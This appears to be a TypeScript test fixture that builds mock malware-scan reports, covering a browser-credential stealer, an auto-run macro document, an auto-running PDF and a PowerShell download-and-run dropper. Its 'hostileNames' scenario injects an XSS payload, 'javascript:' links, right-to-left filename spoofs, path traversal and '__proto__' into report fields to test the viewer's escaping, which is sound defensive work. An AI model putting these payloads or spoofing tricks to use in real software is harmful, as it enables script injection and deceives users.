import type {
  BehaviourId,
  EngineSignal,
  FileFormat,
  Proof,
  Report,
  RuleMatch,
} from "../shared/report.ts";

type WithoutId<Item> = Item extends { id: string } ? Omit<Item, "id"> : never;
export type NewProof = WithoutId<Proof>;

type PeDetails = NonNullable<Report["pe"]>;
type OfficeDetails = NonNullable<Report["office"]>;
type PdfDetails = NonNullable<Report["pdf"]>;

const hex = (seed: number, length: number) =>
  Array.from({ length }, (_, index) =>
    ((seed * (index + 7) * 31 + index * index * 5 + (index >> 2)) % 16).toString(16),
  ).join("");

const hashesFrom = (seed: number): Report["hashes"] => ({
  md5: hex(seed, 32),
  sha1: hex(seed + 1, 40),
  sha256: hex(seed + 2, 64),
});

const kinds: Record<FileFormat, Report["file"]["kind"]> = {
  exe: "pe",
  dll: "pe",
  driver: "pe",
  powershell: "script",
  javascript: "script",
  vbscript: "script",
  batch: "script",
  ooxml: "office",
  ole: "office",
  rtf: "office",
  pdf: "pdf",
  zip: "archive",
  rar: "archive",
  "seven-zip": "archive",
  cab: "archive",
  iso: "archive",
  msi: "archive",
  gzip: "archive",
  tar: "archive",
  elf: "other",
  "mach-o": "other",
  shortcut: "other",
  image: "other",
  html: "other",
  text: "other",
  unknown: "other",
};

export const fileOf = (format: FileFormat, name: string, size = 48_640): Report["file"] => ({
  name,
  size,
  format,
  kind: kinds[format],
});

export const buildReport = (changes: Partial<Report> = {}): Report => ({
  schema: 1,
  engine: { version: "0.1.0", rulepack: "test-pack" },
  file: fileOf("exe", "setup.exe"),
  hashes: hashesFrom(3),
  stages: { type: "done", structure: "done", rules: "done", strings: "done" },
  gaps: [],
  parts: [],
  evidence: [],
  signals: [],
  behaviours: [],
  rules: [],
  strings: { total: 0, kept: [] },
  indicators: [],
  ...changes,
});

function withEvidence(report: Report, proofs: NewProof[]): { report: Report; ids: string[] } {
  const added = proofs.map((proof, index) => ({
    ...proof,
    id: `e${report.evidence.length + index + 1}`,
  }));
  return {
    report: { ...report, evidence: [...report.evidence, ...added] },
    ids: added.map(({ id }) => id),
  };
}

export function withSignal(
  original: Report,
  id: EngineSignal,
  ...proofs: [NewProof, ...NewProof[]]
): Report {
  const { report, ids } = withEvidence(original, proofs);
  const earlier = report.signals.find((signal) => signal.id === id);
  const others = report.signals.filter((signal) => signal.id !== id);
  return {
    ...report,
    signals: [...others, { id, evidence: [...(earlier?.evidence ?? []), ...ids] }],
  };
}

export function withBehaviour(
  original: Report,
  id: BehaviourId,
  ...proofs: [NewProof, ...NewProof[]]
): Report {
  const { report, ids } = withEvidence(original, proofs);
  return { ...report, behaviours: [...report.behaviours, { id, evidence: ids }] };
}

export const fact = (label: string, value: string): NewProof => ({ kind: "fact", label, value });

export const ruleMatch = (changes: Partial<RuleMatch> = {}): RuleMatch => {
  const name = changes.name ?? "Example_Lumma_Decoder";
  return {
    key: `example-rules/${name}`,
    name,
    source: "Example rules",
    author: "A. Researcher",
    licence: "MIT",
    url: "https://rules.example/lumma.yar",
    grade: "malicious",
    total: 1,
    matches: [
      {
        pattern: "$decoder",
        offset: 4_608,
        length: 16,
        hex: "8b45fc33d2b91a00",
        text: ".E.3....",
      },
    ],
    ...changes,
  };
};

const signalOfGrade = {
  malicious: "rule-malicious",
  suspicious: "rule-suspicious",
  ungraded: undefined,
} as const;

export function withRule(original: Report, changes: Partial<RuleMatch> = {}): Report {
  const match = ruleMatch(changes);
  const report = { ...original, rules: [...original.rules, match] };
  const signal = signalOfGrade[match.grade];
  return signal ? withSignal(report, signal, { kind: "rule", rule: match.key }) : report;
}

const program = (changes: Partial<PeDetails> = {}): PeDetails => ({
  machine: "x86-64",
  subsystem: "Windows GUI",
  builtAt: "2026-11-02T09:14:07Z",
  imageBase: 0x1_4000_0000,
  entryPoint: 0x1a40,
  dotnet: false,
  sections: [
    {
      name: ".text",
      virtualAddress: 0x1000,
      virtualSize: 0x8a10,
      rawOffset: 0x400,
      rawSize: 0x8c00,
      entropy: 6.41,
      executable: true,
      writable: false,
    },
    {
      name: ".data",
      virtualAddress: 0xa000,
      virtualSize: 0x1200,
      rawOffset: 0x9000,
      rawSize: 0x1200,
      entropy: 3.02,
      executable: false,
      writable: true,
    },
  ],
  imports: [
    { library: "KERNEL32.dll", delayed: false, functions: ["CreateFileW", "ReadFile"] },
    { library: "USER32.dll", delayed: false, functions: ["MessageBoxW"] },
  ],
  exports: [],
  resources: [{ kind: "version", name: "1", language: 1033, offset: 0xa200, size: 748 }],
  versionInfo: [
    { name: "ProductName", value: "Example Setup" },
    { name: "FileVersion", value: "2.4.1.0" },
  ],
  richHeader: [{ tool: 259, version: 33_140, count: 12 }],
  signature: { status: "none", certificates: [] },
  packers: [],
  ...changes,
});

const word = (changes: Partial<OfficeDetails> = {}): OfficeDetails => ({
  application: "word",
  encrypted: false,
  macros: [],
  links: [],
  dde: [],
  embedded: [],
  ...changes,
});

const pdf = (changes: Partial<PdfDetails> = {}): PdfDetails => ({
  version: "1.7",
  encrypted: false,
  objects: 24,
  hiddenNames: 0,
  actions: [],
  scripts: [],
  embedded: [],
  ...changes,
});

const RIGHT_TO_LEFT = String.fromCodePoint(0x202e);
const ZERO_WIDTH = String.fromCodePoint(0x200b);
const MARKUP = "<img src=x onerror=alert(1)>";

function stealer(): Report {
  let report = buildReport({
    file: fileOf("exe", "invoice_2026.exe", 412_160),
    hashes: {
      ...hashesFrom(5),
      imphash: hex(9, 32),
      authentihash: hex(10, 64),
      ssdeep: "6144:kQ2bT9vWcQnY1xR4:kQWT9O5n+xR4",
      tlsh: `T1${hex(11, 70).toUpperCase()}`,
    },
    pe: program({
      pdbPath: "C:\\build\\out\\loader.pdb",
      overlay: { offset: 398_336, size: 13_824, entropy: 7.91 },
      imports: [
        {
          library: "KERNEL32.dll",
          delayed: false,
          functions: ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"],
        },
        { library: "WINHTTP.dll", delayed: true, functions: ["WinHttpOpen", "WinHttpConnect"] },
      ],
    }),
    strings: {
      total: 1_842,
      kept: [
        { offset: 201_216, encoding: "utf16", text: "\\Google\\Chrome\\User Data\\Login Data" },
        { offset: 201_344, encoding: "ascii", text: "https://panel.example/api" },
        { offset: 201_402, encoding: "ascii", text: "wallet.dat" },
      ],
    },
    indicators: [
      { kind: "url", value: "https://panel.example/api" },
      { kind: "domain", value: "panel.example" },
      { kind: "ipv4", value: "203.0.113.24" },
      { kind: "file-path", value: "%APPDATA%\\Bitcoin\\wallet.dat" },
      {
        kind: "registry-key",
        value: "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
      },
    ],
  });
  report = withRule(report, {
    name: "Example_Lumma_Decoder",
    family: "lumma",
    description: "Finds the routine Lumma uses to decode its addresses",
    reference: "https://rules.example/notes/lumma",
    total: 2,
    matches: [
      {
        pattern: "$decoder",
        offset: 4_608,
        length: 8,
        hex: "8b45fc33d2b91a00",
        text: ".E.3....",
      },
      {
        pattern: "$path",
        offset: 201_216,
        length: 10,
        hex: "4c6f67696e2044617461",
        text: "Login Data",
      },
    ],
  });
  report = withRule(report, {
    name: "Sample_Lumma_Strings",
    key: "sample-rules/Sample_Lumma_Strings",
    source: "Sample rules",
    author: "B. Analyst",
    licence: "BSD-2-Clause",
    family: "lumma",
  });
  report = withRule(report, { name: "Example_Generic_Loader", grade: "ungraded" });
  report = withSignal(report, "stored-secrets", {
    kind: "bytes",
    offset: 201_216,
    hex: "4c006f00670069006e002000",
    text: "\\Google\\Chrome\\User Data\\Login Data",
  });
  report = withSignal(report, "unsigned", fact("Signature", "None in the file"));
  report = withSignal(
    report,
    "code-injection",
    fact("Imports", "VirtualAllocEx, WriteProcessMemory, CreateRemoteThread"),
  );
  report = withBehaviour(report, "reads-browser-passwords", {
    kind: "bytes",
    offset: 201_216,
    hex: "4c006f00670069006e002000",
    text: "\\Google\\Chrome\\User Data\\Login Data",
  });
  return withBehaviour(report, "talks-over-http", fact("Imports", "WinHttpOpen, WinHttpConnect"));
}

function macroDocument(): Report {
  const source = [
    "Sub AutoOpen()",
    '  Set runner = CreateObject("Example.Runner")',
    '  runner.Start "report.exe"',
    "End Sub",
  ].join("\n");
  const report = withSignal(
    buildReport({
      file: fileOf("ooxml", "parcel-notice.docm", 58_112),
      hashes: hashesFrom(13),
      parts: [{ name: "word/vbaProject.bin", format: "ole", size: 14_336, sha256: hex(14, 64) }],
      office: word({
        macros: [
          {
            name: "ThisDocument",
            autoRun: ["AutoOpen"],
            calls: ["CreateObject"],
            source,
            truncated: false,
          },
        ],
      }),
    }),
    "macro-autorun",
    { kind: "code", origin: "ThisDocument", line: 1, text: "Sub AutoOpen()" },
    { kind: "code", origin: "ThisDocument", line: 3, text: 'runner.Start "report.exe"' },
  );
  return withBehaviour(report, "runs-macro", {
    kind: "code",
    origin: "ThisDocument",
    line: 1,
    text: "Sub AutoOpen()",
  });
}

function remoteTemplate(): Report {
  const target = "https://files.example.test/letter.dotm";
  return withSignal(
    buildReport({
      file: fileOf("ooxml", "letter.docx", 21_504),
      hashes: hashesFrom(17),
      office: word({
        links: [{ kind: "template", origin: "word/_rels/settings.xml.rels", target }],
      }),
      indicators: [{ kind: "url", value: target, origin: "word/_rels/settings.xml.rels" }],
    }),
    "remote-content",
    { kind: "code", origin: "word/_rels/settings.xml.rels", text: target },
  );
}

function activePdf(): Report {
  const report = withSignal(
    buildReport({
      file: fileOf("pdf", "tax-refund.pdf", 96_256),
      hashes: hashesFrom(19),
      pdf: pdf({
        hiddenNames: 2,
        actions: [
          { object: "7 0", trigger: "OpenAction", action: "JavaScript", target: "9 0" },
          { object: "12 0", trigger: "OpenAction", action: "Launch", target: "viewer.exe" },
        ],
        scripts: [{ object: "9 0", source: 'app.alert("Loading");', truncated: false }],
        embedded: [{ name: "viewer.exe", size: 30_720, format: "exe" }],
      }),
    }),
    "pdf-active",
    { kind: "code", origin: "object 12 0", text: "/OpenAction /S /Launch /F (viewer.exe)" },
    { kind: "code", origin: "object 9 0", line: 1, text: 'app.alert("Loading");' },
  );
  return withBehaviour(report, "runs-pdf-script", {
    kind: "code",
    origin: "object 9 0",
    line: 1,
    text: 'app.alert("Loading");',
  });
}

function layeredScript(): Report {
  const report = withSignal(
    buildReport({
      file: fileOf("powershell", "update.ps1", 9_216),
      hashes: hashesFrom(23),
      script: {
        layers: [
          { method: "base64", text: "$next = Expand-Example $packed", truncated: false },
          {
            method: "gzip",
            text: 'Get-Example "https://cdn.example.test/stage" | Start-Example',
            truncated: true,
          },
        ],
        techniques: ["encoded command", "download and run"],
      },
      indicators: [{ kind: "url", value: "https://cdn.example.test/stage", origin: "layer 2" }],
    }),
    "script-dropper",
    { kind: "code", origin: "layer 1", line: 1, text: "$next = Expand-Example $packed" },
    {
      kind: "code",
      origin: "layer 2",
      line: 1,
      text: 'Get-Example "https://cdn.example.test/stage" | Start-Example',
    },
  );
  return withBehaviour(
    withBehaviour(report, "hides-code", fact("Layers", "2")),
    "downloads-files",
    { kind: "code", origin: "layer 2", line: 1, text: "https://cdn.example.test/stage" },
  );
}

function signedProgram(): Report {
  return buildReport({
    file: fileOf("exe", "photo-viewer-setup.exe", 2_411_520),
    hashes: hashesFrom(29),
    pe: program({
      signature: {
        status: "matches",
        countersignedAt: "2026-10-01T08:00:00Z",
        certificates: [
          {
            subject: "CN=Example Software Ltd, O=Example Software Ltd, C=US",
            issuer: "CN=Example Code Signing CA, O=Example Trust, C=US",
            serial: "0a:1b:2c:3d",
            thumbprint: hex(31, 40),
            validFrom: "2026-01-01T00:00:00Z",
            validTo: "2027-01-01T00:00:00Z",
          },
        ],
      },
    }),
    strings: { total: 9_310, kept: [{ offset: 77, encoding: "ascii", text: "Example Software" }] },
  });
}

function packedProgram(): Report {
  const report = buildReport({
    file: fileOf("exe", "game-tool.exe", 187_904),
    hashes: hashesFrom(37),
    pe: program({
      packers: ["UPX"],
      sections: [
        {
          name: "UPX1",
          virtualAddress: 0x1000,
          virtualSize: 0x2d000,
          rawOffset: 0x400,
          rawSize: 0x2ca00,
          entropy: 7.92,
          executable: true,
          writable: true,
        },
      ],
    }),
  });
  return withSignal(
    withSignal(report, "packed", fact("Section UPX1", "Entropy 7.92"), fact("Packer", "UPX")),
    "unsigned",
    fact("Signature", "None in the file"),
  );
}

const lockedDocument = (): Report =>
  buildReport({
    file: fileOf("ooxml", "payslip.docx", 33_792),
    hashes: hashesFrom(41),
    gaps: ["encrypted"],
    office: word({ encrypted: true }),
  });

const archive = (): Report =>
  buildReport({
    file: fileOf("zip", "holiday-photos.zip", 5_242_880),
    hashes: hashesFrom(43),
    stages: { type: "done", structure: "skipped", rules: "done", strings: "done" },
    gaps: ["unsupported"],
  });

const stoppedScan = (): Report =>
  withSignal(
    buildReport({
      file: fileOf("exe", "large-installer.exe", 73_400_320),
      hashes: hashesFrom(47),
      stages: { type: "done", structure: "done", rules: "timed-out", strings: "waiting" },
      pe: program(),
    }),
    "unsigned",
    fact("Signature", "None in the file"),
  );

const manyStrings = (): Report =>
  buildReport({
    file: fileOf("exe", "text-heavy.exe", 31_457_280),
    hashes: hashesFrom(53),
    pe: program(),
    strings: {
      total: 412_093,
      kept: Array.from({ length: 20_000 }, (_, index) => ({
        offset: index * 24,
        encoding: index % 5 === 0 ? ("utf16" as const) : ("ascii" as const),
        text: `example string ${index}`,
      })),
    },
  });

function hostileNames(): Report {
  const macroName = `${MARKUP}${RIGHT_TO_LEFT}${"M".repeat(400)}`;
  let report = buildReport({
    file: fileOf("ooxml", `${MARKUP}${RIGHT_TO_LEFT}fdp.${"long".repeat(50)}\n.docm`),
    hashes: hashesFrom(59),
    parts: [{ name: `../../${MARKUP}`, format: "ole", size: 512, sha256: hex(61, 64) }],
    office: word({
      macros: [
        {
          name: macroName,
          autoRun: [macroName],
          calls: [MARKUP],
          source: `Sub ${MARKUP}()${ZERO_WIDTH}\nEnd Sub`,
          truncated: false,
        },
      ],
      links: [
        { kind: "template", origin: MARKUP, target: "javascript:alert(1)" },
        {
          kind: "template",
          origin: MARKUP,
          target: `https://${"deep.".repeat(40)}example.test/${MARKUP}`,
        },
      ],
      embedded: [{ name: `${MARKUP}${RIGHT_TO_LEFT}gnp.exe`, size: 512, format: "exe" }],
    }),
    strings: { total: 1, kept: [{ offset: 0, encoding: "ascii", text: `${MARKUP}${ZERO_WIDTH}` }] },
    indicators: [
      { kind: "url", value: "javascript:alert(1)" },
      { kind: "domain", value: `${MARKUP}.example` },
    ],
  });
  report = withRule(report, {
    name: "__proto__",
    author: MARKUP,
    description: `${MARKUP}${RIGHT_TO_LEFT}`,
    family: "constructor",
    part: `../../${MARKUP}`,
    matches: [
      { pattern: "$a", offset: 0, length: 28, hex: "3c696d67", text: `${MARKUP}${RIGHT_TO_LEFT}` },
    ],
  });
  report = withSignal(report, "macro-autorun", {
    kind: "code",
    origin: macroName,
    line: 1,
    text: `Sub ${MARKUP}()${ZERO_WIDTH}`,
  });
  report = withSignal(report, "remote-content", {
    kind: "code",
    origin: MARKUP,
    text: "javascript:alert(1)",
  });
  report = withSignal(report, "embedded-program", fact(MARKUP, `${RIGHT_TO_LEFT}gnp.exe`));
  return withSignal(report, "disguised-name", fact(MARKUP, `${RIGHT_TO_LEFT}fdp.docm`));
}

export const scenarios = {
  stealer,
  macroDocument,
  remoteTemplate,
  activePdf,
  layeredScript,
  signedProgram,
  packedProgram,
  lockedDocument,
  archive,
  stoppedScan,
  manyStrings,
  hostileNames,
} satisfies Record<string, () => Report>;

export type ScenarioName = keyof typeof scenarios;
